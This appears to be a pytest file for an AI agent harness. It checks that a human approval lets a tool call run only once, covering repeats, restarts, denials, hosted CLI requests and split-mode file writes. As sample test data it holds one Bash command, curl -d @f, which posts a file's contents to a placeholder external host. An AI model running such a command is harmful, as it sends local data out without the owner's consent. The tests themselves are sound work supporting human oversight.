"""An approval lets its call run once.

The approval is marked used in the same commit that marks its call as started, or, for a hosted CLI, just before the
CLI is told it may go on. The same call again, with the same id and arguments in the same run, is asked again. A
restart before the mark still runs the call, once. A restart after it never runs the call on that approval again."""
from __future__ import annotations

import asyncio
import json
import time

import pytest

from harness import migrations
from harness.app_stores import SessionStores
from harness.config import BackendConfig
from harness.db import Database
from harness.llm import Completion
from harness.manager import Manager
from harness.policy import ALLOW, ASK, Decision
from harness.runner import INTERRUPTED
from test_daemon import Script, call, events, make_cfg, needs_pinned_dirs, wait_status
from waits import scaled

RULES = [{"tool": "list_files", "action": "ask", "reason": "test"},
         {"tool": "write_file", "action": "ask", "reason": "test"}]
LIST = call("list_files", 0, path=".")
WRITE = call("write_file", 0, path="a.txt", content="approved\n")
TOOL, ARGS = "Bash", {"command": "curl -d @f https://example.invalid"}


def _spy(m: Manager, entered: asyncio.Event | None = None) -> list[str]:
    """The tools that were really run, in order. With `entered`, a call sets it and then never returns."""
    ran: list[str] = []
    dispatch = m.runner._dispatch

    async def spy(sid, s, call_, name, *rest):
        ran.append(name)
        if entered is not None:
            entered.set()
            await asyncio.Event().wait()
        return await dispatch(sid, s, call_, name, *rest)
    m.runner._dispatch = spy  # type: ignore[method-assign]
    return ran


async def _next_card(m: Manager, sid: str, seen: set[str]) -> dict:
    """The next approval the run waits on that is not in `seen`; fails if the run ends without one."""
    async with asyncio.timeout(scaled(20)):
        while True:
            new = [a for a in m.db.sessions.pending_approvals(sid) if a["id"] not in seen]
            if new:
                seen.add(new[0]["id"])
                return new[0]
            assert m.db.sessions.get_session(sid)["status"] not in ("done", "failed"), "it was not asked again"
            await asyncio.sleep(0.01)


@pytest.mark.parametrize("steps", [
    [Completion(tool_calls=[LIST]), Completion(tool_calls=[LIST])],
    [Completion(tool_calls=[LIST, LIST])],
], ids=["in the next turn", "twice in one turn"])
def test_the_same_call_again_in_one_run_is_asked_again(tmp_path, steps):
    m = Manager(make_cfg(tmp_path, rules=RULES), chat=Script([*steps, Completion(content="done")]))
    ran = _spy(m)

    async def body():
        await m.start()
        try:
            sid, seen = m.create("look around", project="guarded")["id"], set()
            first = await _next_card(m, sid, seen)
            m.decide(sid, first["id"], approve=True)
            second = await _next_card(m, sid, seen)
            assert ran == ["list_files"]
            assert (second["tool_call_id"], second["args"]) == (first["tool_call_id"], first["args"])
            m.decide(sid, second["id"], approve=False, note="once is enough")
            await wait_status(m, sid, "done")
            assert ran == ["list_files"]
        finally:
            await m.stop()
    asyncio.run(body())


@needs_pinned_dirs
def test_a_change_refused_as_stale_is_asked_again_when_the_model_repeats_it(tmp_path):
    """The refusal tells the model to propose the change again. The same id and arguments get a card of their own,
    made from the file as it is now."""
    m = Manager(make_cfg(tmp_path, rules=RULES), chat=Script([Completion(tool_calls=[WRITE]),
                                                              Completion(tool_calls=[WRITE]), Completion(content="ok")]))

    async def body():
        await m.start()
        try:
            sid, seen = m.create("write it", project="guarded")["id"], set()
            first = await _next_card(m, sid, seen)
            target = m.runner.workspace(m.db.sessions.get_session(sid)).root / "a.txt"
            target.write_text("someone else's\n", encoding="utf-8")
            m.decide(sid, first["id"], approve=True)
            second = await _next_card(m, sid, seen)
            assert target.read_text(encoding="utf-8") == "someone else's\n"
            assert "-someone else's" in second["detail"] and "-someone else's" not in first["detail"]
            m.decide(sid, second["id"], approve=True)
            await wait_status(m, sid, "done")
            assert target.read_text(encoding="utf-8") == "approved\n"
            assert [e["ok"] for e in events(m, sid, "tool_result")] == [False, True]
        finally:
            await m.stop()
    asyncio.run(body())


async def _stopped_with_an_approved_call(cfg, started: bool) -> tuple[str, str]:
    """A run whose call was approved, then the Server stopped: just before the call started, or while it ran."""
    m = Manager(cfg, chat=Script([Completion(tool_calls=[LIST])]))
    reached = asyncio.Event()
    _spy(m, reached)
    if not started:
        async def execute(*_args, **_kwargs):
            reached.set()
            await asyncio.Event().wait()
        m.runner._execute = execute  # type: ignore[method-assign]
    await m.start()
    try:
        sid = m.create("look around", project="guarded")["id"]
        aid = (await _next_card(m, sid, set()))["id"]
        m.decide(sid, aid, approve=True)
        await asyncio.wait_for(reached.wait(), scaled(20))
        return sid, aid
    finally:
        await m.stop()
        m.db.close()


@pytest.mark.parametrize("started", [False, True], ids=["before it started", "after it started"])
def test_a_restart_runs_an_approved_call_at_most_once(tmp_path, started):
    cfg = make_cfg(tmp_path, rules=RULES)

    async def body():
        sid, aid = await _stopped_with_an_approved_call(cfg, started)
        # The first reply after the restart repeats the call: whatever the restart made of it, that is one more call.
        m = Manager(cfg, chat=Script([Completion(content="unused"), Completion(tool_calls=[LIST]),
                                      Completion(content="done")]))
        ran = _spy(m)
        await m.start()
        try:
            again = await _next_card(m, sid, {aid})
            assert ran == ([] if started else ["list_files"])
            [result] = [x for x in m.db.sessions.get_session(sid)["context"] if x["role"] == "tool"]
            assert (result["content"] == INTERRUPTED) is started
            m.decide(sid, again["id"], approve=False)
            await wait_status(m, sid, "done")
            assert len(ran) == (0 if started else 1)
        finally:
            await m.stop()
    asyncio.run(body())


def test_a_denial_holds_for_the_same_call_without_another_card(tmp_path):
    m = Manager(make_cfg(tmp_path, rules=RULES), chat=Script([Completion(tool_calls=[LIST]),
                                                              Completion(tool_calls=[LIST]), Completion(content="ok")]))
    ran = _spy(m)

    async def body():
        await m.start()
        try:
            sid = m.create("look around", project="guarded")["id"]
            m.decide(sid, (await _next_card(m, sid, set()))["id"], approve=False)
            await wait_status(m, sid, "done")
            assert ran == [] and [a["status"] for a in m.db.sessions.approvals(sid)] == ["denied"]
            assert [e["ok"] for e in events(m, sid, "tool_result")] == [False, False]
        finally:
            await m.stop()
    asyncio.run(body())


@needs_pinned_dirs
def test_a_call_the_policy_allows_is_not_held_to_a_used_approval(tmp_path):
    """The rule was changed to allow after the first write: the repeated one runs as any allowed write does."""
    cfg = make_cfg(tmp_path, rules=RULES)
    m = Manager(cfg, chat=Script([Completion(tool_calls=[WRITE]), Completion(tool_calls=[WRITE]),
                                  Completion(content="ok")]))

    async def body():
        await m.start()
        try:
            sid = m.create("write it", project="guarded")["id"]
            card = await _next_card(m, sid, set())
            asked = []

            def decide_rules(s, name, args, policy=None, budget=None):
                asked.append(name)
                return Decision(ALLOW, "the rule was changed")
            m.runner._decide_rules = decide_rules  # type: ignore[method-assign]
            m.decide(sid, card["id"], approve=True)
            await wait_status(m, sid, "done")
            assert asked == ["write_file"], "the second call was not decided by the policy"
            assert [e["ok"] for e in events(m, sid, "tool_result")] == [True, True]
        finally:
            await m.stop()
    asyncio.run(body())


# The mark itself, and a hosted CLI's requests
def _session(sessions, sid: str, **fields) -> None:
    sessions.insert_session({"id": sid, "title": "t", "project": "p", "target": "tower", "model": "m",
                             "backend": "claude", "status": "running", "workspace": "", "created_at": 1.0,
                             "updated_at": 1.0, "context": [], "run": {"run_id": "r-" + sid}, **fields})


def _approval(sessions, sid: str, aid: str, status: str, call_id: str = "toolu-1") -> None:
    sessions.insert_approval({"id": aid, "session_id": sid, "tool_call_id": call_id, "tool": TOOL, "args": ARGS,
                              "reason": "asks", "status": status})


def test_only_one_caller_can_use_an_approval_and_only_an_approved_one(tmp_path):
    main = Database(tmp_path / "harness.sqlite3")
    stores = SessionStores(main, tmp_path / "apps")
    try:
        for sid, fields in (("s-web", {}), ("s-app", {"app_id": "shop"})):  # an App's session lives in its own store
            _session(stores.sessions, sid, **fields)
            for status in ("approved", "pending", "denied", "cancelled"):
                _approval(stores.sessions, sid, f"{sid}-{status}", status)
            used = [stores.sessions.use_approval(sid, f"{sid}-{status}")
                    for status in ("approved", "approved", "pending", "denied", "cancelled")]
            assert used == [True, False, False, False, False]
            assert stores.sessions.get_approval(f"{sid}-approved")["status"] == "approved"  # what the owner decided
        assert stores.sessions.use_approval("s-web", "s-app-approved") is False
    finally:
        stores.close()


class _AskAll:
    def decide(self, name, args, budget=None):
        return Decision(ASK, "asks")

    def fingerprint(self):
        return "ask-all"


class _FakeCli:
    def __init__(self):
        self.answers: list[tuple[str, str]] = []

    async def respond_permission(self, request_id, behavior, args, message=""):
        self.answers.append((request_id, behavior))


@pytest.fixture
def hosted(tmp_path):
    m = Manager(make_cfg(tmp_path))
    m.runner.policy = lambda s: _AskAll()
    _session(m.db.sessions, "s1")
    yield m
    m.db.close()


REQUEST = {"tool_name": TOOL, "input": ARGS, "tool_use_id": "toolu-1"}


def _decide(m: Manager, approval: dict, status: str) -> None:
    m.db.sessions.decide_approval(approval["id"], status, "")
    m.runner.approval_events[approval["id"]].set()


async def _waiting_card(m: Manager, seen: set[str]) -> dict:
    card = await _next_card(m, "s1", seen)
    async with asyncio.timeout(scaled(10)):
        while card["id"] not in m.runner.approval_events:
            await asyncio.sleep(0.01)
    return card


def test_a_hosted_request_repeated_after_it_was_allowed_is_asked_again(hosted):
    _approval(hosted.db.sessions, "s1", "a-1", "approved")  # approved, not used: a restart came before the answer
    cli = _FakeCli()

    async def body():
        await hosted.runner._authorize_cli("s1", cli, "r1", REQUEST)
        assert cli.answers == [("r1", "allow")]
        task = asyncio.create_task(hosted.runner._authorize_cli("s1", cli, "r2", REQUEST))
        card = await _waiting_card(hosted, {"a-1"})
        assert cli.answers == [("r1", "allow")], "allowed again on the used approval"
        assert card["tool_call_id"] == "toolu-1"  # the newest approval of the id is this request's
        _decide(hosted, card, "denied")
        await asyncio.wait_for(task, scaled(10))
        assert cli.answers == [("r1", "allow"), ("r2", "deny")]
    asyncio.run(body())


def test_two_hosted_requests_waiting_on_one_card_do_not_both_run_on_it(hosted):
    cli = _FakeCli()

    async def body():
        seen: set[str] = set()
        first = asyncio.create_task(hosted.runner._authorize_cli("s1", cli, "r1", REQUEST))
        card = await _waiting_card(hosted, seen)
        second = asyncio.create_task(hosted.runner._authorize_cli("s1", cli, "r2", REQUEST))
        await asyncio.sleep(0.05)  # it joins the wait on the same card
        _decide(hosted, card, "approved")
        again = await _waiting_card(hosted, seen)
        assert [behavior for _, behavior in cli.answers] == ["allow"]
        _decide(hosted, again, "denied")
        await asyncio.wait_for(asyncio.gather(first, second), scaled(10))
        assert sorted(behavior for _, behavior in cli.answers) == ["allow", "deny"]
    asyncio.run(body())


def test_a_denied_hosted_request_sent_again_stays_denied_without_a_card(hosted):
    _approval(hosted.db.sessions, "s1", "a-1", "denied")
    cli = _FakeCli()
    for request_id in ("r1", "r2"):
        asyncio.run(asyncio.wait_for(hosted.runner._authorize_cli("s1", cli, request_id, REQUEST), scaled(10)))
    assert cli.answers == [("r1", "deny"), ("r2", "deny")]
    assert [a["id"] for a in hosted.db.sessions.approvals("s1")] == ["a-1"]


def _split_session(tmp_path) -> Manager:
    """A hosted session in split mode: its CLI asks, then calls the harness's own file tools over MCP."""
    cfg = make_cfg(tmp_path)
    cfg.backends["claude"] = BackendConfig(enabled=True, model="claude-opus-5", tool_mode="split")
    m = Manager(cfg)
    m.runner.policy = lambda s: _AskAll()
    root = tmp_path / "split"
    root.mkdir()
    _session(m.db.sessions, "s1", project="scratch", model="claude-opus-5", workspace=str(root))
    return m


async def _split_ask(m: Manager, cli: _FakeCli, request_id: str, args: dict, seen: set[str], status: str) -> dict:
    task = asyncio.create_task(m.runner._authorize_cli("s1", cli, request_id, {
        "tool_name": "mcp__harness__write_file", "input": args, "tool_use_id": "toolu-1"}))
    card = await _waiting_card(m, seen)
    _decide(m, card, status)
    await asyncio.wait_for(task, scaled(10))
    return card


@needs_pinned_dirs
def test_a_split_mode_call_runs_once_per_approval(tmp_path):
    """The CLI's request and the tool call it leads to are one call: they share one approval, which then is used."""
    m = _split_session(tmp_path)
    cli, args, seen = _FakeCli(), {"path": "a.txt", "content": "approved\n"}, set()

    async def body():
        await _split_ask(m, cli, "r1", args, seen, "approved")
        text, ok = await m.runner.mcp_call("s1", "write_file", args, "toolu-1")
        assert ok, text
        target = m.runner.split_workspace(m.db.sessions.get_session("s1")).root / "a.txt"
        assert target.read_text(encoding="utf-8") == "approved\n"
        assert (await m.runner.mcp_call("s1", "write_file", args, "toolu-1"))[1] is False
        target.write_text("newer\n", encoding="utf-8")
        await _split_ask(m, cli, "r2", args, seen, "denied")
        assert cli.answers == [("r1", "allow"), ("r2", "deny")]
        assert (await m.runner.mcp_call("s1", "write_file", args, "toolu-1"))[1] is False
        assert target.read_text(encoding="utf-8") == "newer\n"
    try:
        asyncio.run(body())
    finally:
        m.db.close()


@needs_pinned_dirs
def test_a_split_mode_change_refused_as_stale_is_asked_again(tmp_path):
    m = _split_session(tmp_path)
    cli, args, seen = _FakeCli(), {"path": "a.txt", "content": "approved\n"}, set()

    async def body():
        target = m.runner.split_workspace(m.db.sessions.get_session("s1")).root / "a.txt"
        await _split_ask(m, cli, "r1", args, seen, "approved")
        target.write_text("someone else's\n", encoding="utf-8")
        text, ok = await m.runner.mcp_call("s1", "write_file", args, "toolu-1")
        assert not ok and "changed after" in text
        card = await _split_ask(m, cli, "r2", args, seen, "approved")
        assert "-someone else's" in card["detail"]
        text, ok = await m.runner.mcp_call("s1", "write_file", args, "toolu-1")
        assert ok, text
        assert target.read_text(encoding="utf-8") == "approved\n"
    try:
        asyncio.run(body())
    finally:
        m.db.close()


def test_an_approval_given_before_the_update_counts_as_used(tmp_path):
    """The store cannot say which of them already let their call run, so the call is asked again. A card nobody has
    answered yet can still be approved, and its call then runs."""
    path = tmp_path / "harness.sqlite3"
    steps = migrations.discover()
    old = Database(path, migrations=[step for step in steps if step[0] <= 68])
    try:
        for sid, status in (("s1", "approved"), ("s2", "pending"), ("s3", "denied")):
            now = time.time()
            old.conn.execute("INSERT INTO sessions (id, title, project, target, model, backend, status, workspace, "
                             "created_at, updated_at, context, run) VALUES (?, 't', 'p', 'tower', 'm', 'local', "
                             "'running', '', ?, ?, '[]', ?)", (sid, now, now, json.dumps({"run_id": "r-" + sid})))
            old.conn.execute("INSERT INTO approvals (id, session_id, tool_call_id, tool, args, reason, detail, status, "
                             "note, created_at, token, run_id) VALUES (?, ?, 'c1', ?, ?, 'asks', '', ?, '', ?, '', ?)",
                             ("a-" + sid, sid, TOOL, json.dumps(ARGS), status, now, "r-" + sid))
    finally:
        old.close()
    db = Database(path)
    try:
        found = {sid: db.sessions.approval_for_exact_call(sid, "c1", TOOL, ARGS) for sid in ("s1", "s2", "s3")}
        assert {sid: (a["status"], a["used_at"] is not None) for sid, a in found.items()} == {
            "s1": ("approved", True), "s2": ("pending", False), "s3": ("denied", False)}
        assert db.sessions.use_approval("s1", "a-s1") is False
        assert db.sessions.decide_approval("a-s2", "approved", "")
        assert db.sessions.use_approval("s2", "a-s2") is True
    finally:
        db.close()
